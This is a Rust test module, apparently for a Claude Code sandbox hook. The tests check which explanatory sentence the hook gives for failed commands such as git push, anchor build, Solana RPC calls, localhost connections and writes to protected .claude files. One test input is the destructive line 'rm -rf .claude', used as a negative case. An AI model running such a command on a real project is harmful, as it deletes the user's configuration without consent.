            ),
            // No process has that number.
            ("kill 99999 && echo stopped", failed("kill 99999 failed: no such process")),
            (
                "kill -TERM 99999; echo $?",
                failed("bash: kill: (99999) - No such process"),
            ),
            // The browser is not installed.
            (
                "cd app && npx playwright test",
                failed(
                    "browserType.launch: Executable doesn't exist at /u/Library/Caches/ms-playwright/\
                     chromium-1140/chrome-mac/Chromium.app\nLooks like Playwright was just installed or \
                     updated. Please run: npx playwright install",
                ),
            ),
        ] {
            if let Some(said) = sentence(line, &output, &place) {
                blamed.push(format!("{line}: {said}"));
            }
        }
        assert!(blamed.is_empty(), "{}", blamed.join("\n"));
    }

    /// The same commands, where the sandbox did stop them, keep their sentence.
    #[test]
    fn what_the_sandbox_caused_is_still_blamed_on_it() {
        let place = place(&[]);
        for (line, output, said) in [
            (
                "git push",
                failed("ssh: connect to host github.com port 22: Operation not permitted"),
                "Sandbox blocked the login for `git push`; not a login problem, it works outside the sandbox.",
            ),
            (
                "cd app && kill 4242 2>&1 | tail -1",
                worked("kill 4242 failed: operation not permitted"),
                "Sandbox lets `kill` reach only this command's own processes; others were not reached, it \
                 works outside the sandbox.",
            ),
            (
                "pkill -f vite",
                failed(""),
                "Sandbox lets `pkill` reach only this command's own processes; others were not reached, it \
                 works outside the sandbox.",
            ),
            (
                "git fetch origin",
                failed("fatal: unable to access 'https://github.com/acme/app.git/': CONNECT tunnel failed, \
                        response 403"),
                "Sandbox blocked the login for `git fetch`; not a login problem, it works outside the sandbox.",
            ),
        ] {
            assert_eq!(sentence(line, &output, &place).as_deref(), Some(said), "{line}");
        }
    }

    #[test]
    fn a_line_that_leaves_by_itself_gets_none() {
        let place = place(&["git push *", "gh pr *"]);
        let denied = failed("git@github.com: Permission denied (publickey).");
        for line in ["git push", "gh pr list", "git push && gh pr create --fill"] {
            assert_eq!(sentence(line, &denied, &place), None, "{line}");
        }
        assert!(sentence("git push | tail -3", &denied, &place).is_some());
    }

    #[test]
    fn what_the_settings_exclude_counts_too() {
        let place = place(&["make deploy*"]);
        let output = failed("curl: (6) Could not resolve host: example.com");
        let said = sentence("make deploy 2>&1 | tail", &output, &place);
        assert!(said.is_some_and(|s| s.starts_with("Sandbox blocked `make deploy`;")));
    }

    const CLUSTER: &str =
        "Sandbox blocked `solana` from the cluster's RPC host; not a network problem, it works \
                           outside the sandbox.";

    /// What the Solana CLI, `spl-token` and `anchor deploy` print when they can't reach their RPC host.
    fn unreached(url: &str) -> String {
        format!("Error: error sending request for url ({url})")
    }

    /// The hosts the plugin's block closes at `tier`, as `sandbox.network.deniedDomains` has them.
    fn closing(tier: crate::policy::tier::Tier) -> Place {
        let mut place = place(&[]);
        let closed = crate::firewall::domain::builtin().deny_domains_at(tier);
        place.settings.denied_hosts = closed.into_iter().map(str::to_string).collect();
        place
    }

    #[test]
    fn an_rpc_host_the_settings_leave_open_gets_none() {
        use crate::policy::tier::Tier;
        let devnet = unreached("https://api.devnet.solana.com/");
        let mainnet = unreached("https://api.mainnet-beta.solana.com/");
        // At Relaxed the block closes mainnet only.
        let relaxed = closing(Tier::Relaxed);
        let said = sentence(
            "solana balance --url devnet 2>&1 | tail -1",
            &worked(&devnet),
            &relaxed,
        );
        assert_eq!(said, None);
        let said = sentence(
            "solana balance -um 2>&1 | tail -1",
            &worked(&mainnet),
            &relaxed,
        );
        assert_eq!(said.as_deref(), Some(CLUSTER));
        let medium = closing(Tier::Medium);
        let said = sentence(
            "solana balance --url devnet 2>&1 | tail -1",
            &worked(&devnet),
            &medium,
        );
        assert_eq!(said.as_deref(), Some(CLUSTER));
        // Nothing closed: a host that was not reached was not reached for another cause.
        let said = sentence(
            "solana balance -um 2>&1 | tail -1",
            &worked(&mainnet),
            &place(&[]),
        );
        assert_eq!(said, None);
    }

    #[test]
    fn a_closed_rpc_host_is_explained() {
        let place = closing(crate::policy::tier::Tier::High);
        let devnet = unreached("https://api.devnet.solana.com/");
        let said = sentence("solana balance 2>&1 | tail -1", &worked(&devnet), &place);
        assert_eq!(said.as_deref(), Some(CLUSTER));
        let provider = unreached("https://x.solana-mainnet.quiknode.pro/abc/");
        let said = sentence("cd app && spl-token accounts", &failed(&provider), &place);
        assert!(said.is_some_and(|s| s.contains("`spl-token` from the cluster's RPC host")));
        let said = sentence("cd app && anchor deploy", &failed(&devnet), &place);
        assert!(said.is_some_and(|s| s.contains("`anchor deploy` from the cluster's RPC host")));
    }

    #[test]
    fn an_rpc_host_that_stays_open_gets_none() {
        let place = closing(crate::policy::tier::Tier::High);
        for url in [
            "http://127.0.0.1:8899/",
            "https://rpc.ankr.com/solana",
            "https://api.devnet.solana.com.example.org/",
        ] {
            let output = unreached(url);
            assert_eq!(
                sentence("solana balance | tail -1", &failed(&output), &place),
                None,
                "{url}"
            );
        }
        let other = failed("Error: Dynamic program error: No default signer found");
        assert_eq!(sentence("cd app && solana airdrop 1", &other, &place), None);
    }

    const ANCHOR: &str =
        "Sandbox blocked `anchor` from switching the Solana version; the project is fine, it \
                          works outside the sandbox.";

    /// What avm 1.x printed inside, where the project's Anchor takes another Solana version than the active one.
    const AVM: &str = "Error: setting up Solana 2.1.0 resolved from recommended Solana for anchor 0.31.1 \
                       (anchor-lang dep in /p/programs/x/Cargo.toml)\n\nCaused by:\n    Failed to activate Solana \
                       2.1.0 with `agave-install`";

    /// What Anchor printed inside without avm 1.x, where the project names another Solana version.
    const WENT_ON: &str =
        "Failed to override `solana` version to 3.1.9, using 3.1.10 instead\n   Compiling x v0.1.0";

    #[test]
    fn anchor_that_cannot_switch_the_solana_version_is_explained() {
        let project = std::env::temp_dir().join(format!("failure_anchor_{}", std::process::id()));
        std::fs::create_dir_all(project.join("programs/x")).unwrap();
        let toolchain = "[toolchain]\nanchor_version = \"0.31.1\"\n";
        std::fs::write(project.join("Anchor.toml"), toolchain).unwrap();
        let in_project = Place {
            cwd: project.join("programs/x"),
            ..place(&[])
        };
        let agave =
            "Error: \"Unable to save /h/.config/solana/install/config.yml: Os { code: 1, kind: \
                     PermissionDenied, message: \\\"Operation not permitted\\\" }\"";
        let broken =
            format!("{WENT_ON}\nerror: could not compile `x` (lib) due to 2 previous errors");
        for (line, output) in [
            ("anchor build", failed(AVM)),
            ("anchor build 2>&1 | tail -15", worked(AVM)),
            ("cd programs/x && anchor test --skip-deploy", failed(AVM)),
            ("anchor build", failed(&broken)),
            ("anchor build", failed(agave)),
        ] {
            let said = sentence(line, &output, &in_project);
            assert_eq!(said.as_deref(), Some(ANCHOR), "{line}");
        }
        for (line, output) in [
            // It went on with the active version, and that worked.
            ("anchor build 2>&1 | tail", worked(WENT_ON)),
            (
                "anchor build",
                failed("error[E0425]: cannot find value `y` in this scope"),
            ),
            (
                "anchor build",
                failed("error: couldn't create a temp dir: Operation not permitted (os error 1)"),
            ),
            ("cargo build-sbf", failed(AVM)),
        ] {
            assert_eq!(sentence(line, &output, &in_project), None, "{line}");
        }
        // No Anchor project here.
        assert_eq!(sentence("anchor build", &failed(AVM), &place(&[])), None);
        let _ = std::fs::remove_dir_all(&project);
    }

    /// As create-solana-dapp lays a project out, with the program in `anchor/`.
    #[test]
    fn the_project_of_anchor_is_where_the_line_goes_first() {
        let root = std::env::temp_dir().join(format!("failure_anchor_cd_{}", std::process::id()));
        std::fs::create_dir_all(root.join("anchor/programs/x")).unwrap();
        std::fs::write(
            root.join("anchor/Anchor.toml"),
            "[provider]\ncluster = \"localnet\"\n",
        )
        .unwrap();
        let at_root = Place {
            cwd: root.clone(),
            ..place(&[])
        };
        for line in [
            "cd anchor && anchor build",
            "cd anchor; cd programs/x && anchor build 2>&1 | tail",
            &format!("cd {} && anchor build", root.join("anchor").display()),
        ] {
            let said = sentence(line, &failed(AVM), &at_root);
            assert_eq!(said.as_deref(), Some(ANCHOR), "{line}");
        }
        for line in [
            "anchor build",
            "anchor build && cd anchor",
            "cd \"$P\" && anchor build",
        ] {
            assert_eq!(sentence(line, &failed(AVM), &at_root), None, "{line}");
        }
        let _ = std::fs::remove_dir_all(&root);
    }

    /// What git prints inside where the branches differ in a file that Claude Code protects.
    fn unlink(files: &[&str]) -> String {
        let lines = files
            .iter()
            .map(|f| format!("error: unable to unlink old '{f}': Operation not permitted"));
        lines.collect::<Vec<_>>().join("\n") + "\nSwitched to branch 'feature'"
    }

    /// Timing assertions run where `SAFE_AI_SKILL_PERF` is set, as in the integration tests.
    fn perf_assertions_enabled() -> bool {
        std::env::var_os("SAFE_AI_SKILL_PERF").is_some()
    }

    /// git names each file it could not replace on a line of its own; a checkout of a branch far away names
    /// tens of thousands. The sentence is said in time linear in the output, long before the hook's 10 s run out,
    /// and says the same.
    #[test]
    fn many_files_git_names_are_read_in_linear_time() {
        let names: Vec<String> = (0..20_000)
            .map(|i| format!(".claude/skills/s{i}/SKILL.md"))
            .collect();
        let mut files: Vec<&str> = names.iter().map(String::as_str).collect();
        // Each name once, as it comes first.
        files.extend(["a", ".claude/skills/s1/SKILL.md", "b"]);
        let output = unlink(&files);
        let started = std::time::Instant::now();
        let said = sentence("git checkout main", &worked(&output), &place(&[]));
        let took = started.elapsed();
        let three = "`.claude/skills/s0/SKILL.md`, `.claude/skills/s1/SKILL.md`, \
                     `.claude/skills/s2/SKILL.md` and 19999 more, files Claude Code protects";
        assert!(
            said.as_deref().is_some_and(|s| s.contains(three)),
            "{said:?}"
        );
        if perf_assertions_enabled() {
            assert!(took < std::time::Duration::from_millis(500), "{took:?}");
        }
    }

    #[test]
    fn git_that_cannot_replace_a_protected_file_is_explained() {
        let place = place(&[]);
        let one = unlink(&[".claude/settings.json"]);
        let said = sentence("git switch feature", &worked(&one), &place);
        assert_eq!(
            said.as_deref(),
            Some(
                "Sandbox blocked `git switch` from replacing `.claude/settings.json`, a file Claude \
                 Code protects; it still holds what was there before, which `git commit -a` would \
                 take along. Claude Code protects these files since they can run code, so running \
                 `git switch` outside the sandbox is the user's call."
            )
        );
        let two = unlink(&[".mcp.json", ".claude/skills/x/SKILL.md", ".mcp.json"]);
        let said = sentence("git checkout main && git pull", &failed(&two), &place);
        assert!(
            said.as_deref().is_some_and(|s| s.contains(
                "from replacing `.mcp.json` and `.claude/skills/x/SKILL.md`, files Claude Code \
                 protects; they still hold"
            )),
            "{said:?}"
        );
        let many = unlink(&["a", "b", "c", "d", "e"]);
        let said = sentence("git -C app stash pop", &failed(&many), &place);
        assert!(
            said.as_deref()
                .is_some_and(|s| s.contains("`a`, `b`, `c` and 2 more")),
            "{said:?}"
        );
        // A merge is told this, not the signing key.
        let said = sentence("git merge feature", &failed(&one), &place);
        assert!(
            said.as_deref()
                .is_some_and(|s| s.starts_with("Sandbox blocked `git merge` from replacing")),
            "{said:?}"
        );
        assert!(may_show(&worked(&one)));
        for (line, output) in [
            ("git switch feature", worked("Switched to branch 'feature'")),
            (
                "git checkout x",
                failed("error: pathspec 'x' did not match any file(s) known to git"),
            ),
            // No git that writes the work tree.
            ("rm -rf .claude", failed(&one)),
            ("git status", worked(&one)),
        ] {
            assert_eq!(sentence(line, &output, &place), None, "{line}");
        }
    }

    fn linux(excluded: &[&str]) -> Place {
        Place {
            os: Os::Linux,
            ..place(excluded)
        }
    }

    /// What clients print where nothing took their connection to this machine.
    const REFUSED: &[&str] = &[
        "curl: (7) Failed to connect to localhost port 3000 after 0 ms: Couldn't connect to server",
        "curl: (7) Failed to connect to 127.0.0.1 port 8899: Connection refused",
        "TypeError: fetch failed\n    at node:internal/deps/undici/undici:13502:13 {\n  [cause]: Error: connect \
         ECONNREFUSED 127.0.0.1:3000\n      at TCPConnectWrap.afterConnect [as oncomplete] (node:net:1611:16) {\n    \
         errno: -111,\n    code: 'ECONNREFUSED',",
        "TypeError: fetch failed\n  [cause]: AggregateError [ECONNREFUSED]: \n      at internalConnectMultiple \
         (node:net:1139:18) {\n    code: 'ECONNREFUSED',\n    [errors]: [ [Error], [Error] ]\n  }",
        "Error: failed to get recent blockhash: FetchError: request to http://localhost:8899/ failed, reason: ",
        "Error: failed to get recent blockhash: FetchError: request to http://127.0.0.1:8899/ failed, reason: \
         connect ECONNREFUSED 127.0.0.1:8899",
        "Error: error sending request for url (http://localhost:8899/)",
        "psql: error: connection to server at \"localhost\" (::1), port 5432 failed: Connection refused\n\tIs the \
         server running on that host and accepting TCP/IP connections?",
        "psql: could not connect to server: Connection refused\n\tIs the server running on host \"localhost\" \
         (127.0.0.1) and accepting\n\tTCP/IP connections on port 5432?",
        "Could not connect to Redis at 127.0.0.1:6379: Connection refused",
        "ERROR 2003 (HY000): Can't connect to MySQL server on '127.0.0.1:3306' (111)",
        "Error: P1001: Can't reach database server at `localhost:5432`",
        "requests.exceptions.ConnectionError: HTTPConnectionPool(host='localhost', port=8000): Max retries \
         exceeded with url: / (Caused by NewConnectionError(': Failed to establish a new connection: [Errno 111] \
         Connection refused'))",
        "Get \"http://localhost:8080/health\": dial tcp [::1]:8080: connect: connection refused",
        "Error: page.goto: net::ERR_CONNECTION_REFUSED at http://localhost:5173/",
        "ERROR 2003 (HY000): Can't connect to server on '127.0.0.1' (115)",
        "ConnectionRefusedError: [Errno 111] Connect call failed ('127.0.0.1', 5432)",
        "localhost:5432 - no response",
        "Error: connect ECONNREFUSED \u{1b}[33m127.0.1.1\u{1b}[39m:3000",
        "Error: user lookup failed: connect ECONNREFUSED 127.0.0.1:5432",
    ];

    #[test]
    fn on_linux_a_server_on_another_localhost_is_explained() {
        let linux = linux(&[]);
        for output in REFUSED {
            for (line, output) in [
                ("curl -sS http://localhost:3000/api/health", failed(output)),
                ("npx tsx scripts/init.ts 2>&1 | tail -20", worked(output)),
                ("cd app && npm test", failed(output)),
            ] {
                let said = sentence(line, &output, &linux);
                assert_eq!(said.as_deref(), Some(LOCALHOST), "{line}: {}", output.text);
            }
            assert_eq!(
                sentence("curl localhost:3000", &failed(output), &place(&[])),
                None
            );
        }
        // A validator that another command started.
        let tests = "anchor test --skip-local-validator";
        assert_eq!(
            sentence(tests, &failed(REFUSED[5]), &linux).as_deref(),
            Some(LOCALHOST)
        );
        assert_eq!(
            sentence("solana balance -ul | tail -1", &worked(REFUSED[6]), &linux).as_deref(),
            Some(LOCALHOST)
        );
    }

    #[test]
    fn a_refusal_the_sandbox_did_not_cause_gets_none() {
        let psql = linux(&["psql *"]);
        let linux = linux(&[]);
        let node = failed(REFUSED[2]);
        for (line, output) in [
            // The line starts the server, and talks to it on the same `localhost`.
            ("npm run dev & sleep 3; curl localhost:3000", &node),
            ("solana-test-validator -r >/dev/null 2>&1 & sleep 5 && npm test", &node),
            ("anchor test", &node),
            ("npx start-server-and-test dev http://localhost:3000 test", &node),
            // What is printed is from before.
            ("grep -rn ECONNREFUSED logs | head", &worked(REFUSED[2])),
            ("cat app.log", &node),
            ("git log -p | grep -n 127.0.0.1", &worked(REFUSED[1])),
            ("docker compose logs api | tail -20", &worked(REFUSED[2])),
            ("vercel logs https://app.vercel.app | tail", &worked(REFUSED[2])),
            // Nothing hid the status of a call that worked.
            ("npm test", &worked(REFUSED[2])),
            // Another host, a socket, an address that only starts like this machine's.
            ("npm run migrate", &failed("Error: connect ECONNREFUSED 10.0.0.5:5432")),
            (
                "psql",
                &failed("psql: error: connection to server on socket \"/var/run/postgresql/.s.PGSQL.5432\" \
                         failed: No such file or directory"),
            ),
            ("npm test", &failed("Error: connect ECONNREFUSED 127.0.0.10:80")),
            ("npm test", &failed("Error: connect ECONNREFUSED fe80::1:3000")),
            ("npm test", &failed("curl: (7) Failed to connect to mylocalhost port 80: Connection refused")),
            (
                "npm test",
                &failed("curl: (7) Failed to connect to localhost.example.com port 80: Connection refused"),
            ),
            // The server took it, then broke off.
            ("npm test", &failed("FetchError: request to http://localhost:3000/ failed, reason: socket hang up")),
        ] {
            assert_eq!(sentence(line, output, &linux), None, "{line}: {}", output.text);
        }
        // Claude Code takes the line out by itself.
        assert_eq!(
            sentence("psql -h localhost", &failed(REFUSED[7]), &psql),
            None
        );
        assert!(sentence("psql -h localhost | head", &failed(REFUSED[7]), &psql).is_some());
    }

    /// What clients print where they looked up a host by themselves and found none.
    const NOT_FOUND: &[&str] = &[
        "Error: getaddrinfo ENOTFOUND db.abcdefgh.supabase.co\n    at GetAddrInfoReqWrap.onlookupall \
         [as oncomplete] (node:dns:120:26) {\n  errno: -3008,\n  code: 'ENOTFOUND',",
        "Error: getaddrinfo EAI_AGAIN ep-cool-name-123456.us-east-2.aws.neon.tech",
        "psql: error: could not translate host name \"db.example.rds.amazonaws.com\" to address: Temporary \
         failure in name resolution",
        "psql: error: could not translate host name \"db.example.com\" to address: nodename nor servname \
         provided, or not known",
        "ERROR 2005 (HY000): Unknown MySQL server host 'mysql.example.com' (-3)",
        "ERROR 2005 (HY000): Unknown server host 'mariadb.example.com' (-3)",
        "failed to connect to `host=db.example.com user=app database=app`: hostname resolving error (lookup \
         db.example.com on 127.0.0.53:53: read udp 127.0.0.1:41000->127.0.0.53:53: read: connection refused)",
        "dial tcp: lookup db.example.com: no such host",
        "MongoServerSelectionError: querySrv ENOTFOUND _mongodb._tcp.cluster0.abcde.mongodb.net",
        "Error: querySrv ETIMEOUT _mongodb._tcp.cluster0.abcde.mongodb.net",
        "Error: P1001: Can't reach database server at `db.abcdefgh.supabase.co`:`5432`",
    ];

    #[test]
    fn a_host_that_a_client_looks_up_by_itself_is_explained_on_linux_and_a_mac() {
        let linux = linux(&[]);
        let mac = place(&[]);
        for place in [&linux, &mac] {
            for output in NOT_FOUND {
                for (line, output) in [
                    ("npx prisma migrate deploy", failed(output)),
                    ("npm run db:migrate 2>&1 | tail -5", worked(output)),
                ] {
                    let said = sentence(line, &output, place);
                    let os = place.os;
                    assert_eq!(
                        said.as_deref(),
                        Some(LOOKUP),
                        "{os:?} {line}: {}",
                        output.text
                    );
                }
                let alone = sentence("npm run migrate", &worked(output), place);
                assert_eq!(alone, None, "{output}");
            }
            // Where the database isn't there, the server that needs it isn't either.
            let both = format!("{}\n{}", NOT_FOUND[0], REFUSED[2]);
            let said = sentence("npm run e2e", &failed(&both), place);
            assert_eq!(said.as_deref(), Some(LOOKUP));
        }
        for output in [
            // A service of Docker Compose, which no host outside finds either.
            "Error: getaddrinfo ENOTFOUND db",
            "psql: error: could not translate host name \"postgres\" to address: Name or service not known",
            // Names that only a network of their own has.
            "Error: getaddrinfo ENOTFOUND postgres.railway.internal",
            "dial tcp: lookup redis.default.svc.cluster.local on 127.0.0.53:53: no such host",
            // Not Go's lookup.
            "Error: user lookup failed: no row for admin.example",
            // curl and git go through the proxy.
            "curl: (6) Could not resolve host: api.example.com",
        ] {
            for place in [&linux, &mac] {
                let said = sentence("npm run migrate", &failed(output), place);
                assert_eq!(said, None, "{:?} {output}", place.os);
            }
        }
    }

    #[test]
    fn a_command_that_cannot_work_inside_is_told_before_the_network() {
        let linux = linux(&["make deploy*"]);
        let docker = "Cannot connect to the Docker daemon at unix:///var/run/docker.sock.";
        let output = format!("{docker}\n{}", REFUSED[0]);
        let said = sentence(
            "docker ps | head; curl localhost:3000",
            &failed(&output),
            &linux,
        );
        assert!(
            said.as_deref()
                .is_some_and(|s| s.starts_with("Sandbox blocked the Docker daemon for `docker`;")),
            "{said:?}"
        );
        // "Could not resolve host" stays a sign of what the settings let out.
        let output = format!("curl: (6) Could not resolve host: x.io\n{}", NOT_FOUND[0]);
        let said = sentence("make deploy 2>&1 | tail", &failed(&output), &linux);
        assert!(
            said.as_deref()
                .is_some_and(|s| s.starts_with("Sandbox blocked `make deploy`;")),
            "{said:?}"
        );
        // A local validator that `solana` didn't reach is not a closed RPC host.
        let said = sentence("solana balance | tail -1", &worked(REFUSED[6]), &linux);
        assert_eq!(said.as_deref(), Some(LOCALHOST));
        // On a Mac `gh` that can't reach its host is told as a login, once, and a host not found otherwise.
        let mac = place(&[]);
        let output = format!("error connecting to api.github.com\n{}", NOT_FOUND[0]);
        let line = "gh pr checks 1 | head; npm run migrate";
        let login = sentence(
            line,
            &failed(&format!("{output}\nCould not resolve host")),
            &mac,
        );
        assert_eq!(login.as_deref(), Some(GH));
        assert_eq!(
            sentence(line, &failed(&output), &mac).as_deref(),
            Some(LOOKUP)
        );
    }

    /// What the model is told about one path that Claude Code protects.
    fn protects(path: &str) -> String {
        format!(
            "Sandbox blocked changing `{path}`, a path Claude Code protects; not a file permission \
             problem. The command has to run outside the sandbox, with the user's approval."
        )
    }

    /// What the sandbox printed on a Mac (the probe of 1.3.12, `@anthropic-ai/sandbox-runtime` 0.0.83) for writes to
    /// the paths Claude Code protects: solana-ai-kit's `/update`, `/firewall` and `skills.sh add`, and its
    /// `install.sh` into a new folder.
    #[test]
    fn a_write_to_a_path_claude_code_protects_is_explained() {
        let place = place(&[]);
        let python = "Traceback (most recent call last):\n  File \"<string>\", line 1, in <module>\nPermissionError: \
                      [Errno 1] Operation not permitted: '/p/.claude/.settings.json.admzqcxh' -> \
                      '/p/.claude/settings.json'";
        let node = "Error: EPERM: operation not permitted, open '.claude/settings.json'\n    at Object.writeFileSync \
                    (node:fs:2483:20) {\n  errno: -1,\n  code: 'EPERM',\n  syscall: 'open',\n  path: \
                    '.claude/settings.json'\n}";
        for (line, output, path) in [
            (
                "cd /p && cp new.md /p/.claude/agents/solana-guide.md && echo copied",
                failed("cp: /p/.claude/agents/solana-guide.md: Operation not permitted"),
                "/p/.claude/agents/solana-guide.md",
            ),
            (
                "cd . && python3 scripts/firewall.py relaxed",
                failed(python),
                "/p/.claude/settings.json",
            ),
            (
                "set -e; cd /p; d=$(mktemp -d /p/.claude/skills/ext/abc.partial.XXXX); echo $d",
                failed("mktemp: mkdtemp failed on /p/.claude/skills/ext/abc.partial.qmcH: Operation not permitted"),
                "/p/.claude/skills/ext/abc.partial.qmcH",
            ),
            (
                "bash install.sh /p/newapp",
                failed("cp: /p/newapp/.claude/agents/./x.md: Operation not permitted"),
                "/p/newapp/.claude/agents/./x.md",
            ),
            (
                "echo '{}' > .mcp.json && echo wrote",
                failed("/bin/bash: .mcp.json: Operation not permitted"),
                ".mcp.json",
            ),
            (
                "cd . && printf '[submodule]\\n' >> .gitmodules",
                failed("/bin/bash: .gitmodules: Operation not permitted"),
                ".gitmodules",
            ),
            (
                "cd . && rm .claude/commands/x.md",
                failed("rm: .claude/commands/x.md: Operation not permitted"),
                ".claude/commands/x.md",
            ),
            (
                "node scripts/sync.js",
                failed(node),
                ".claude/settings.json",
            ),
            // The pipe ends with 0.
            (
                "cp new.md .claude/agents/y.md 2>&1 | tail -3",
                worked("cp: .claude/agents/y.md: Operation not permitted"),
                ".claude/agents/y.md",
            ),
            // Linux and WSL2.
            (
                "cd . && cp a.md .claude/agents/x.md",
                failed("cp: cannot create regular file '.claude/agents/x.md': Read-only file system"),
                ".claude/agents/x.md",
            ),
            (
                "npx prettier --write .",
                failed("[error] .vscode/settings.json: Error: EPERM: operation not permitted, open \
                        '/p/.vscode/settings.json'"),
                "/p/.vscode/settings.json",
            ),
        ] {
            assert!(may_show(&output), "{line}");
            let said = sentence(line, &output, &place);
            assert_eq!(said, Some(protects(path)), "{line}");
        }
        let many: Vec<String> = ["a", "b", "c", "d", "e"]
            .iter()
            .map(|n| format!("cp: .claude/agents/{n}.md: Operation not permitted"))
            .collect();
        let said = sentence("./install.sh", &failed(&many.join("\n")), &place);
        assert_eq!(
            said.as_deref(),
            Some(
                "Sandbox blocked changing `.claude/agents/a.md`, `.claude/agents/b.md`, \
                 `.claude/agents/c.md` and 2 more, paths Claude Code protects; not a file permission \
                 problem. The command has to run outside the sandbox, with the user's approval."
            )
        );
    }

    #[test]
    fn a_write_the_sandbox_did_not_refuse_gets_none() {
        let place = place(&[]);
        let denied = "cp: .claude/agents/x.md: Operation not permitted";
        for (line, output) in [
            // The same error outside.
            (
                "cd . && cp new.md missing/.claude/agents/z.md",
                failed("cp: missing/.claude/agents/z.md: No such file or directory"),
            ),
            (
                "cd . && cp a.md .claude/agents/x.md",
                failed("cp: .claude/agents/x.md: Permission denied"),
            ),
            // Not a path Claude Code protects.
            (
                "cd . && cp a b/c.txt",
                failed("cp: b/c.txt: Operation not permitted"),
            ),
            (
                "cp a /p/.claude/settings.json.bak",
                failed("cp: /p/.claude/settings.json.bak: Operation not permitted"),
            ),
            (
                "cp a .claude/x.md",
                failed("cp: .claude/x.md: Operation not permitted"),
            ),
            // What is printed is from before.
            ("cat build.log | tail", worked(denied)),
            ("grep -rn 'not permitted' logs", failed(denied)),
            // Nothing hid the status of a call that worked.
            ("./scripts/setup.sh", worked(denied)),
        ] {
            assert_eq!(sentence(line, &output, &place), None, "{line}");
        }
        // Claude Code takes the line out by itself.
        let out = super::tests::place(&["cp *"]);
        assert_eq!(
            sentence("cp a.md .claude/agents/x.md", &failed(denied), &out),
            None
        );
    }

    /// What the Settings sentence says about `git worktree add`, before what follows for `-b`.
    const WORKTREE: &str =
        "Sandbox blocked `git worktree add` from the repository's settings; the repository is \
                            fine, it works outside the sandbox.";

    /// git 2.50 inside, where Claude Code protects `.git/worktrees`: the first worktree of a repository, and another.
    #[test]
    fn a_worktree_that_git_could_not_record_is_explained() {
        let place = place(&[]);
        let first = |name: &str| {
            format!(
                "Preparing worktree (new branch '{name}')\nfatal: could not create leading directories of \
                 '.git/worktrees/{name}': Operation not permitted"
            )
        };
        let another = |name: &str| {
            format!(
                "Preparing worktree (new branch '{name}')\nfatal: could not create directory of \
                 '.git/worktrees/{name}': Operation not permitted"
            )
        };
        let made = |branch: &str| {
            format!(
                "{WORKTREE} It made branch `{branch}` before it failed, so run it without `-b`: `git worktree \
                 add <path> {branch}`."
            )
        };
        for (line, output, said) in [
            (
                "git worktree add -b feat .worktrees/feat && cd .worktrees/feat && npm install",
                failed(&first("feat")),
                made("feat"),
            ),
            (
                "cd . && git worktree add -b feat9 .worktrees/feat9",
                failed(&another("feat9")),
                made("feat9"),
            ),
            (
                "git worktree add -b feat4 .worktrees/feat4 2>&1 | tail -2",
                worked(&another("feat4")),
                made("feat4"),
            ),
            (
                "git -C app worktree add -bfix ../fix && make",
                failed(&first("fix")),
                made("fix"),
            ),
            // Without `-b` there is no new branch, and `-B` makes it again.
            (
                "echo start; git worktree add .worktrees/feat3 feat3",
                failed("start\nPreparing worktree (checking out 'feat3')\nfatal: could not create directory of \
                        '.git/worktrees/feat3': Operation not permitted"),
                WORKTREE.to_string(),
            ),
            (
                "git worktree add .worktrees/x x && npm install",
                failed(&another("x")),
                WORKTREE.to_string(),
            ),
            (
                "git worktree add -B feat .worktrees/feat && npm install",
                failed(&first("feat")),
                WORKTREE.to_string(),
            ),
            // Linux and WSL2.
            (
                "git worktree add -b feat .worktrees/feat && npm install",
                failed("fatal: could not create leading directories of '.git/worktrees/feat': Read-only file \
                        system"),
                made("feat"),
            ),
        ] {
            assert_eq!(sentence(line, &output, &place), Some(said), "{line}");
        }
        // Alone, where the settings let `git worktree add` out: Claude Code keeps it in the sandbox all the same when
        // its path is absolute, starts with `~` or has `..` (the probe's own outputs).
        let kit = super::tests::place(&["git worktree add *", "git clone *"]);
        for (line, name) in [
            ("git worktree add -b wa ../wt-wa", "wt-wa"),
            ("git worktree add -b wb /w/elsewhere/wt-wb", "wt-wb"),
            ("git worktree add -b wc ~/wt-wc", "wt-wc"),
        ] {
            let branch = &line["git worktree add -b ".len()..line.rfind(' ').unwrap_or(0)];
            let output = format!(
                "Preparing worktree (new branch '{branch}')\nfatal: could not create leading directories of \
                 '.git/worktrees/{name}': Operation not permitted"
            );
            assert_eq!(
                sentence(line, &failed(&output), &kit),
                Some(made(branch)),
                "{line}"
            );
        }
        // Where its path stays in the project, Claude Code takes it out, and outside the sandbox caused nothing.
        let relative = sentence(
            "git worktree add -b wd .worktrees/wd",
            &failed(&first("wd")),
            &kit,
        );
        assert_eq!(relative, None);
        for (line, output) in [
            (
                "git worktree add -b feat .worktrees/feat && npm install",
                failed("Preparing worktree (new branch 'feat')\nfatal: a branch named 'feat' already exists"),
            ),
            (
                "git worktree add .worktrees/x && npm install",
                failed("fatal: could not create leading directories of '.git/worktrees/x': Permission denied"),
            ),
        ] {
            assert_eq!(sentence(line, &output, &place), None, "{line}");
        }
    }

    /// What the model is told about a `git clone` that the sandbox kept from writing `dir`.
    fn clone_kept(dir: &str) -> String {
        format!(
            "Sandbox blocked `git clone` from writing `{dir}`; not a file permission problem, it works outside the \
             sandbox."
        )
    }

    /// What git printed where it could not make the folder of a clone.
    fn no_work_tree(dir: &str) -> String {
        format!("fatal: could not create work tree dir '{dir}': Operation not permitted")
    }

    /// What git printed on a Mac where it could not copy a sample hook into the new repository's `.git/hooks`.
    fn no_hooks(dir: &str) -> String {
        format!(
            "fatal: cannot copy '/Library/Developer/CommandLineTools/usr/share/git-core/templates/hooks/\
             commit-msg.sample' to '{dir}/.git/hooks/commit-msg.sample': Operation not permitted"
        )
    }

    /// What the probe of 1.3.12 printed inside: a clone into a folder outside the project, alone or not, and one into
    /// the project, which can't fill its `.git/hooks`. Any line, as git's own words name the folder.
    #[test]
    fn a_clone_the_sandbox_kept_from_writing_is_explained() {
        let kit = Place {
            cwd: "/p".into(),
            ..place(&["git clone *"])
        };
        let tests = "git clone https://github.com/a/b.git vendor/b 2>&1 | tail -2";
        for (line, output, dir) in [
            (
                "git clone -q . ../clone",
                failed(&no_work_tree("../clone")),
                "../clone",
            ),
            (
                "git clone -q . ~/tools",
                failed(&no_work_tree("/home/u/tools")),
                "/home/u/tools",
            ),
            (
                "git clone -q . ../c2 && cd ../c2",
                failed(&no_work_tree("../c2")),
                "../c2",
            ),
            (
                "git clone -q . ../c3 && npm --version",
                failed(&no_work_tree("../c3")),
                "../c3",
            ),
            (
                "git clone -q . vendor/lib && cd vendor/lib && ls",
                failed(&no_hooks("/p/vendor/lib")),
                "vendor/lib",
            ),
